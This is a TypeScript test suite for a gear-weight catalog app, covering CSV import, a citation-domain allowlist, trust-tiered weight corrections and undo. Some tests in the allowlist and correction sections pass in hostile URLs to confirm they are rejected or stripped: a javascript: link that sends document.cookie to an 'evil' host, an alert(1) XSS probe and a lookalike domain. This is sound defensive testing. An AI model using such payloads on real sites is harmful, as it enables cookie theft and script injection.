import { eq, sql } from "drizzle-orm";
import { describe, expect, it } from "vitest";
import * as schema from "../server/db/schema";
import { MAX_CATALOG_ID } from "../shared/ops";
import { MG_PER_UNIT } from "../shared/weights";
import { catalogRow, seedCatalogRow, weightOf } from "./helpers/catalog";
import { createTestDb } from "./helpers/db";
import { parseCsv } from "../shared/exporters/csv";
import {
  CATALOG_CSV_HEADERS,
  csvToCatalogRows,
  isCitationUrl,
  serializeCsv,
  specToMg,
} from "../scripts/catalogCsv";
import { runCatalogChecks } from "../scripts/catalogChecks";
import {
  CATALOG_DDL,
  TRUSTED_DOMAINS,
  activeCatalogRows,
  bumpUsage,
  isTrustedSource,
  proposeCorrection,
  recentChanges,
  searchCatalog,
} from "../server/utils/catalog";
import { rankProducts } from "../shared/catalogSearch";
import { undoCatalogEdit } from "../server/utils/catalogVerify";

// A fresh in-memory catalog DB (PGlite, no disk) with the catalog DDL applied.
async function freshCatalogDb() {
  return createTestDb(CATALOG_DDL);
}

/** Make every UPDATE of `table` fail while `when` (a plpgsql condition on NEW) holds: a
 *  write lost part-way, as a dropped connection or a timeout loses one. Answers how to
 *  lift it again. The next createTestDb drops it with the schema. */
async function failUpdatesOf(db: Awaited<ReturnType<typeof freshCatalogDb>>, table: string, when = "true") {
  await db.execute(sql.raw(`create function fail_${table}() returns trigger language plpgsql as $$ begin if ${when} then raise exception 'write to ${table} failed'; end if; return new; end $$`));
  await db.execute(sql.raw(`create trigger fail_${table} before update on ${table} for each row execute function fail_${table}()`));
  return () => db.execute(sql.raw(`drop trigger fail_${table} on ${table}`));
}

describe("specToMg — cited spec → integer milligrams", () => {
  it("converts a simple oz spec (Zpacks Duplex: 19.4 oz)", () => {
    expect(specToMg(19.4, "oz")).toBe(Math.round(19.4 * MG_PER_UNIT.oz));
  });
  it("keeps grams exact (550 g)", () => {
    expect(specToMg(550, "g")).toBe(550_000);
  });
  it("converts kg (Durston X-Dome 2: 1.26 kg)", () => {
    expect(specToMg(1.26, "kg")).toBe(1_260_000);
  });
  it("handles compound lb+oz (WM UltraLite: 1 lb 13 oz)", () => {
    const expected = Math.round(1 * MG_PER_UNIT.lb + 13 * MG_PER_UNIT.oz);
    expect(specToMg(1, "lb", "13 oz")).toBe(expected);
  });
  it("treats '0 oz' secondary as just the primary (2 lb)", () => {
    expect(specToMg(2, "lb", "0 oz")).toBe(Math.round(2 * MG_PER_UNIT.lb));
  });
  it("ignores a REDUNDANT equivalent secondary (same mass restated), not adding it", () => {
    // "29.7 oz / 841.7 g" — secondary g equals the primary oz, must NOT double
    expect(specToMg(29.7, "oz", "841.7 g")).toBe(Math.round(29.7 * MG_PER_UNIT.oz));
    // "4.613 lb / 2.092 kg" — secondary is a LARGER unit, can't be additive
    expect(specToMg(4.613, "lb", "2.092 kg")).toBe(Math.round(4.613 * MG_PER_UNIT.lb));
    // coarsely-rounded equivalent "2 oz / 0.06 kg"
    expect(specToMg(2, "oz", "0.06 kg")).toBe(Math.round(2 * MG_PER_UNIT.oz));
    // messy multi-figure restatement "2 lb 1 oz | 940 g" — >1 number ⇒ ignored
    expect(specToMg(2.1, "lb", "2 lb 1 oz | 940 g")).toBe(Math.round(2.1 * MG_PER_UNIT.lb));
    // a g-equivalent after an oz primary ("1 lb 2 oz" worth restated) stays single
    expect(specToMg(512, "g", "1 lb 2 oz")).toBe(512_000);
  });
  it("still adds a genuine additive remainder near the primary (1 lb 15 oz)", () => {
    expect(specToMg(1, "lb", "15 oz")).toBe(
      Math.round(1 * MG_PER_UNIT.lb + 15 * MG_PER_UNIT.oz),
    );
  });
  it("throws on a bad unit or value", () => {
    expect(() => specToMg(5, "stone" as never)).toThrow();
    expect(() => specToMg(NaN, "g")).toThrow();
  });
});

describe("isCitationUrl", () => {
  it("accepts absolute http(s) URLs with a host", () => {
    expect(isCitationUrl("https://example.com/spec")).toBe(true);
    expect(isCitationUrl("http://www.example.com")).toBe(true);
  });

  it("rejects malformed or non-web citation strings", () => {
    expect(isCitationUrl("https://")).toBe(false);
    expect(isCitationUrl("https://#footnote")).toBe(false);
    expect(isCitationUrl("https://?source=maker")).toBe(false);
    expect(isCitationUrl("ftp://example.com/spec")).toBe(false);
    expect(isCitationUrl("not a URL")).toBe(false);
  });
});

describe("parseCsv — hand-rolled RFC4180-ish", () => {
  it("parses a simple grid", () => {
    expect(parseCsv("a,b,c\n1,2,3\n")).toEqual([
      ["a", "b", "c"],
      ["1", "2", "3"],
    ]);
  });
  it("handles quoted fields with embedded commas", () => {
    expect(parseCsv('name,note\n"Duplex, DCF",light\n')).toEqual([
      ["name", "note"],
      ["Duplex, DCF", "light"],
    ]);
  });
  it("handles escaped double-quotes", () => {
    expect(parseCsv('a\n"he said ""hi"""\n')).toEqual([["a"], ['he said "hi"']]);
  });
  it("handles CRLF and a missing trailing newline", () => {
    expect(parseCsv("a,b\r\n1,2")).toEqual([
      ["a", "b"],
      ["1", "2"],
    ]);
  });
  it("preserves commas/newlines inside quotes", () => {
    expect(parseCsv('x\n"line1\nline2"\n')).toEqual([["x"], ["line1\nline2"]]);
  });
});

describe("serializeCsv + csvToCatalogRows round-trip", () => {
  type Cells = Partial<Record<(typeof CATALOG_CSV_HEADERS)[number], string | number>>;
  /** A catalog CSV under the full header: each record is a valid pack row unless it says otherwise. */
  const csvOf = (...records: Cells[]) =>
    serializeCsv(
      CATALOG_CSV_HEADERS,
      records.map((r) => ({ brand: "X", name: "Y", category_hint: "pack", weight_mg: 100, weight_source: "manufacturer", source_url: "https://x", ...r })),
    );
  const csv = csvOf(
    { brand: "Zpacks", name: "Duplex", variant: "", category_hint: "shelter", weight_mg: 549981, source_url: "https://zpacks.com/products/duplex-tent" },
    { brand: "", name: "Smartwater bottle, 1L", variant: "1L", category_hint: "water", weight_mg: 39000, weight_source: "measured", source_url: "https://example.com/spec" },
  );

  it("round-trips rows, mapping blank brand/variant to null", () => {
    const rows = csvToCatalogRows(csv);
    expect(rows).toHaveLength(2);
    expect(rows[0]).toMatchObject({
      brand: "Zpacks",
      name: "Duplex",
      variant: null,
      categoryHint: "shelter",
      weightMg: 549981,
      weightSource: "manufacturer",
    });
    // the comma in "Smartwater bottle, 1L" must survive quoting
    expect(rows[1].name).toBe("Smartwater bottle, 1L");
    expect(rows[1].brand).toBeNull();
  });

  it("refuses a file whose header lacks a column the build writes, and names it", () => {
    const without = (...cols: string[]) => serializeCsv(CATALOG_CSV_HEADERS.filter((h) => !cols.includes(h)), [{ name: "Y", weight_mg: 100, weight_source: "manufacturer" }]);
    expect(() => csvToCatalogRows(without("kcal"))).toThrow(/missing.*: kcal$/);
    expect(() => csvToCatalogRows(without("common_name", "attributes"))).toThrow(/missing.*: common_name, attributes$/);
    // the columns in another order are the same file
    const [first, ...rest] = csv.trimEnd().split("\n").map((line) => parseCsv(line)[0]!);
    const reversed = serializeCsv([...first!].reverse(), rest.map((cells) => Object.fromEntries(first!.map((h, i) => [h, cells[i]]))));
    expect(csvToCatalogRows(reversed)).toEqual(csvToCatalogRows(csv));
  });

  it("rejects an invalid weight_source", () => {
    expect(() => csvToCatalogRows(csvOf({ weight_source: "guessed" }))).toThrow(/weight_source/);
  });

  it("rejects a non-positive weight_mg", () => {
    expect(() => csvToCatalogRows(csvOf({ weight_mg: 0 }))).toThrow(/weight_mg/);
  });

  it("parses kcal when present, null when blank", () => {
    const rows = csvToCatalogRows(csvOf({ brand: "Clif", name: "Energy Bar", category_hint: "consumable", kcal: 250 }, { brand: "MSR", name: "IsoPro", category_hint: "consumable" }));
    expect(rows[0].kcal).toBe(250);
    expect(rows[1].kcal).toBeNull();
  });

  it("parses the attributes column strictly, null when blank", () => {
    const revelation: Cells = { brand: "EE", name: "Revelation", variant: "20F, 950FP, Regular", attributes: "temp_f=20; fill_power=950; length=Regular", category_hint: "sleep" };
    const rows = csvToCatalogRows(csvOf(revelation, { brand: "Zpacks", name: "Duplex", category_hint: "shelter" }));
    expect(rows[0].attributes).toEqual({ length: "Regular", temp_f: 20, fill_power: 950 });
    expect(rows[1].attributes).toBeNull();
    const bad = csvOf({ ...revelation, attributes: "temp_f=20F; fill_power=950; length=Regular" });
    expect(() => csvToCatalogRows(bad)).toThrow(/row 2 \(Revelation\).*temp_f/);
  });

  it("parses attributes_unpublished as a list of axes, empty when blank", () => {
    const hoody: Cells = { brand: "Acme", name: "Hoody", variant: "Men's", attributes: "fit=Men's", attributes_unpublished: "size", category_hint: "clothing" };
    const rows = csvToCatalogRows(csvOf(hoody, { brand: "Acme", name: "Tent", category_hint: "shelter" }));
    expect(rows[0].attributesUnpublished).toEqual(["size"]);
    expect(rows[1].attributesUnpublished).toEqual([]);
    expect(() => csvToCatalogRows(csvOf({ ...hoody, attributes_unpublished: "colour" }))).toThrow(/attributes_unpublished/);
  });

  it("rejects a non-positive or fractional kcal", () => {
    const bad = (v: string) => csvOf({ category_hint: "consumable", kcal: v });
    expect(() => csvToCatalogRows(bad("0"))).toThrow(/kcal/);
    expect(() => csvToCatalogRows(bad("250.5"))).toThrow(/kcal/);
  });
});

describe("isTrustedSource — citation domain allowlist", () => {
  it("accepts a manufacturer/retailer domain, its www, and subdomains", () => {
    expect(isTrustedSource("https://zpacks.com/products/duplex")).toBe(true);
    expect(isTrustedSource("https://www.thermarest.com/x")).toBe(true);
    expect(isTrustedSource("https://shop.bigagnes.com/x")).toBe(true);
    // listed once, under retailers — guards TRUSTED_DOMAINS against re-adding a duplicate
    expect(isTrustedSource("https://garagegrowngear.com/x")).toBe(true);
  });
  it("rejects untrusted, malformed, and empty sources", () => {
    expect(isTrustedSource("https://random-blog.example.com/x")).toBe(false);
    expect(isTrustedSource("not a url")).toBe(false);
    expect(isTrustedSource("")).toBe(false);
    expect(isTrustedSource(undefined)).toBe(false);
  });
  it("is not fooled by lookalike hosts (the poisoning vector)", () => {
    expect(isTrustedSource("https://zpacks.com.evil.example/x")).toBe(false);
    expect(isTrustedSource("https://notzpacks.com/x")).toBe(false);
  });
  it("rejects a javascript: URL whose authority is a trusted host (XSS/trust bypass)", () => {
    // new URL("javascript://zpacks.com/...") parses hostname as zpacks.com;
    // the scheme guard must stop it counting as a trusted citation.
    expect(isTrustedSource("javascript://zpacks.com/%0aalert(1)")).toBe(false);
  });
  it("trusts no site the catalog audit refuses as a maker's source (a review site)", () => {
    expect(isTrustedSource("https://www.outdoorgearlab.com/reviews/camping-and-hiking/x")).toBe(false);
    expect(isTrustedSource("https://sectionhiker.com/some-review/")).toBe(false);
    // every trusted domain, held to the audit's own provenance rule: a manufacturer
    // weight cited to it must not read as laundered through a review
    const laundered = [...TRUSTED_DOMAINS].filter((domain) =>
      runCatalogChecks([
        {
          brand: "Maker", name: "Thing", commonName: "Tent", variant: null, attributes: null, attributesUnpublished: [],
          categoryHint: "shelter", weightMg: 500_000, kcal: null, weightSource: "manufacturer", sourceUrl: `https://${domain}/thing`, searchTerms: null,
        },
      ]).some((f) => f.code === "provenance"),
    );
    expect(laundered).toEqual([]);
  });
});

describe("proposeCorrection — trust-tiered wiki edits", () => {
  it("applies instantly to an UNVERIFIED (community) value", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db);
    const out = await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 9_000 });
    expect(out.status).toBe("applied");
    expect(await weightOf(db, row.id)).toBe(9_000);
  });

  it("only PROPOSES an uncited change to a VERIFIED value (weight untouched)", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "Zpacks Duplex", weightMg: 504_622, weightSource: "manufacturer", verified: true });
    const out = await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 600_000 });
    expect(out.status).toBe("proposed");
    expect(await weightOf(db, row.id)).toBe(504_622);
  });

  it("APPLIES a cited change to a verified value when the citation is trusted", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "Zpacks Duplex", weightMg: 504_622, weightSource: "manufacturer", verified: true });
    const out = await proposeCorrection(db, {
      catalogItemId: row.id,
      newWeightMg: 540_000,
      sourceUrl: "https://zpacks.com/products/duplex-tent",
    });
    expect(out.status).toBe("applied");
    const after = await catalogRow(db, row.id);
    expect(Number(after.weightMg)).toBe(540_000);
    expect(after.sourceUrl).toContain("zpacks.com");
  });

  it("strips a non-http(s) sourceUrl so it can't be stored or rendered as a link", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db);
    const out = await proposeCorrection(db, {
      catalogItemId: row.id,
      newWeightMg: 9_000,
      sourceUrl: "javascript://x.com/%0afetch('https://evil/?c='+document.cookie)",
    });
    expect(out.status).toBe("applied"); // the weight edit still goes through
    const changes = await recentChanges(db, 10);
    expect(changes[0].sourceUrl).toBeNull(); // but the malicious citation is dropped
  });

  it("won't auto-apply a verified-item change cited by a javascript: trusted-host URL", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "Zpacks Duplex", weightMg: 504_622, weightSource: "manufacturer", verified: true });
    const out = await proposeCorrection(db, {
      catalogItemId: row.id,
      newWeightMg: 540_000,
      sourceUrl: "javascript://zpacks.com/%0aalert(1)",
    });
    expect(out.status).toBe("proposed"); // not trusted → not applied
    expect(await weightOf(db, row.id)).toBe(504_622); // weight untouched
  });

  it("leaves a fix cited to a review site waiting, the row and its source as they were", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "Zpacks Duplex", weightMg: 504_622, weightSource: "manufacturer", verified: true, sourceUrl: "https://zpacks.com/products/duplex-tent" });
    const out = await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 540_000, sourceUrl: "https://www.outdoorgearlab.com/reviews/duplex" });
    expect(out).toMatchObject({ status: "proposed", weightMg: 504_622 });
    const after = await catalogRow(db, row.id);
    expect(Number(after.weightMg)).toBe(504_622);
    expect(after.sourceUrl).toBe("https://zpacks.com/products/duplex-tent");
  });

  // Nothing puts a moved weight back (the seed leaves a corrected row alone), and a
  // citation is checked for its site, not for what its page says.
  it("leaves a large change waiting for a check, on an open row and on a cited one", async () => {
    const db = await freshCatalogDb();
    const open = await seedCatalogRow(db);
    expect(await proposeCorrection(db, { catalogItemId: open.id, newWeightMg: 60_000 })).toMatchObject({ status: "proposed", weightMg: 12_000, waitsFor: "check" });
    expect(await weightOf(db, open.id)).toBe(12_000);
    const cited = await seedCatalogRow(db, { name: "Zpacks Duplex", weightMg: 504_622, weightSource: "manufacturer", verified: true });
    const out = await proposeCorrection(db, { catalogItemId: cited.id, newWeightMg: 50_000, sourceUrl: "https://zpacks.com/products/duplex-tent" });
    expect(out).toMatchObject({ status: "proposed", waitsFor: "check" });
    expect(await weightOf(db, cited.id)).toBe(504_622);
    // an uncited fix to a verified row still waits for its source, large or not
    expect(await proposeCorrection(db, { catalogItemId: cited.id, newWeightMg: 50_000 })).toMatchObject({ status: "proposed", waitsFor: "source" });
  });

  it("measures a fix from where the row stood before the month's fixes, not from the last one", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "Frobozz Megapack", weightMg: 100_000 });
    // 25 g is within what one fix may move 100 g
    expect((await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 125_000 })).status).toBe("applied");
    // and 25 g more is within it from 125 g, but 50 g from where the row stood
    expect(await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 150_000 })).toMatchObject({ status: "proposed", weightMg: 125_000 });
    // a fix back toward where it stood goes through
    expect((await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 110_000 })).status).toBe("applied");
    // and one from before the window no longer counts
    await db.update(schema.catalogEdits).set({ createdAt: new Date(Date.now() - 40 * 24 * 3_600_000) });
    expect((await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 140_000 })).status).toBe("applied");
  });

  it("writes an applied fix and its weight together or not at all", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db);
    // the write that moves the weight is lost
    const lift = await failUpdatesOf(db, "catalog_items");
    await expect(proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 9_000 })).rejects.toThrow();
    // so no edit says it was applied
    expect(await weightOf(db, row.id)).toBe(12_000);
    expect(await recentChanges(db, 10)).toEqual([]);
    await lift();
    // and the same call again does both
    expect(await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 9_000 })).toMatchObject({ status: "applied", weightMg: 9_000 });
    expect(await weightOf(db, row.id)).toBe(9_000);
    expect((await recentChanges(db, 10)).map((c) => [c.status, c.oldWeightMg, c.newWeightMg])).toEqual([["applied", 12_000, 9_000]]);
  });

  it("rejects bad weights / no-ops / missing items", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "X", weightMg: 1_000 });
    expect((await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 0 })).status).toBe("rejected");
    expect((await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 1e12 })).status).toBe("rejected");
    expect((await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 1_000 })).status).toBe("noop");
    expect((await proposeCorrection(db, { catalogItemId: 99_999, newWeightMg: 500 })).status).toBe("notfound");
  });

  it("rejects ids beyond the database serial range before querying them", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "Stake" });

    await expect(bumpUsage(db, [row.id, MAX_CATALOG_ID + 1])).resolves.toBeUndefined();
    expect((await catalogRow(db, row.id)).usageCount).toBe(1);
    expect(
      (await proposeCorrection(db, { catalogItemId: MAX_CATALOG_ID + 1, newWeightMg: 9_000 })).status,
    ).toBe("rejected");
    expect(await undoCatalogEdit(db, MAX_CATALOG_ID + 1)).toContain("edit_id");
  });
});

describe("undoCatalogEdit — one-click undo of an applied edit", () => {
  it("restores the prior weight and won't double-revert", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "Stake" });
    await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 9_000 });
    const changes = await recentChanges(db, 10);
    expect(changes[0].newWeightMg).toBe(9_000);
    expect(changes[0].itemName).toBe("Stake");

    expect(await undoCatalogEdit(db, changes[0].id)).toMatchObject({ row: { id: row.id } });
    expect(await weightOf(db, row.id)).toBe(12_000);
    // reverting a non-applied edit is rejected
    expect(await undoCatalogEdit(db, changes[0].id)).toContain("already undone");
  });

  it("puts the row back and marks its edit undone together or not at all", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "Stake" });
    await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 9_000 });
    const [edit] = await recentChanges(db, 10);
    // the write that marks the edit undone is lost
    const lift = await failUpdatesOf(db, "catalog_edits", "new.status = 'reverted'");
    await expect(undoCatalogEdit(db, edit!.id)).rejects.toThrow();
    // so the row still holds what the edit wrote, and the edit still stands
    expect(await weightOf(db, row.id)).toBe(9_000);
    expect((await recentChanges(db, 10))[0]!.status).toBe("applied");
    await lift();
    // and the same call again undoes it, where a row put back alone left an edit that
    // could never be undone ("has changed since") and stood in the way of older ones
    expect(await undoCatalogEdit(db, edit!.id)).toMatchObject({ rejected: false, row: { id: row.id, name: "Stake" } });
    expect(await weightOf(db, row.id)).toBe(12_000);
    expect((await recentChanges(db, 10))[0]!.status).toBe("reverted");
  });

  it("refuses to revert a stale (non-latest) applied edit", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "Stake", weightMg: 100_000 });
    await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 110_000 }); // edit A
    await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 120_000 }); // edit B (newest)
    const changes = await recentChanges(db, 10); // newest first → [B, A]
    const editA = changes[1].id;
    // reverting the older edit A would silently drop B → must be rejected
    expect(await undoCatalogEdit(db, editA)).toContain("newer applied edit");
    expect(await weightOf(db, row.id)).toBe(120_000); // unchanged
  });

  it("turns down a fix still waiting for review, once, without touching the row", async () => {
    const db = await freshCatalogDb();
    // a verified row takes an uncited fix as proposed
    const row = await seedCatalogRow(db, { name: "Stake", weightSource: "manufacturer", verified: true });
    expect((await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 9_000 })).status).toBe("proposed");
    const [fix] = await recentChanges(db, 10);
    expect(await undoCatalogEdit(db, fix!.id)).toMatchObject({ rejected: true, row: { id: row.id } });
    expect(await weightOf(db, row.id)).toBe(12_000);
    expect((await recentChanges(db, 10))[0]!.status).toBe("rejected");
    expect(await undoCatalogEdit(db, fix!.id)).toContain("already turned down");
  });

  it("turns down a fix whose row is gone, answering no row", async () => {
    const db = await freshCatalogDb();
    const row = await seedCatalogRow(db, { name: "Stake", weightSource: "manufacturer", verified: true });
    await proposeCorrection(db, { catalogItemId: row.id, newWeightMg: 9_000 });
    const [fix] = await recentChanges(db, 10);
    await db.delete(schema.catalogItems).where(eq(schema.catalogItems.id, row.id));
    expect(await undoCatalogEdit(db, fix!.id)).toEqual({ rejected: true, row: null });
  });
});

describe("activeCatalogRows — the import matcher's pool", () => {
  it("returns active rows in the autocomplete's result shape (weight a number, nullables null)", async () => {
    const db = await freshCatalogDb();
    await db.insert(schema.catalogItems).values([
      { brand: "MSR", name: "PocketRocket 2 Stove", weightMg: 73_000, weightSource: "manufacturer", verified: true },
      { name: "Retired thing", weightMg: 1_000, weightSource: "community", verified: false, status: "removed" },
    ]);
    const rows = await activeCatalogRows(db);
    expect(rows).toHaveLength(1);
    expect(rows[0]).toMatchObject({ brand: "MSR", name: "PocketRocket 2 Stove", weightMg: 73_000, variant: null, kcal: null });
    expect(typeof rows[0]!.weightMg).toBe("number");
  });
});

describe("searchCatalog — cut by row, or by product on request", () => {
  it("answers a product query with twelve rows by default, and with the whole product when asked", async () => {
    const db = await freshCatalogDb();
    await db.insert(schema.catalogItems).values(
      Array.from({ length: 16 }, (_, i) => ({
        brand: "El Coyote",
        name: "AlphaLite 900 Quilt",
        variant: `Size ${i + 1}`,
        weightMg: 500_000 + i,
        weightSource: "manufacturer",
        verified: true,
      })),
    );
    await db.insert(schema.catalogItems).values({ brand: "El Coyote", name: "AlphaLite Hood", weightMg: 60_000, weightSource: "manufacturer", verified: true });
    // by row: what the connector and the candidate dedup read, capped at the limit
    expect(await searchCatalog(db, "alphalite")).toHaveLength(12);
    // by product: both products, the quilt with all sixteen of its versions together
    const whole = await searchCatalog(db, "alphalite", undefined, rankProducts);
    expect(whole).toHaveLength(17);
    expect(whole.filter((r) => r.name === "AlphaLite 900 Quilt")).toHaveLength(16);
    expect(new Set(whole.slice(0, 16).map((r) => r.name)).size).toBe(1);
  });
});
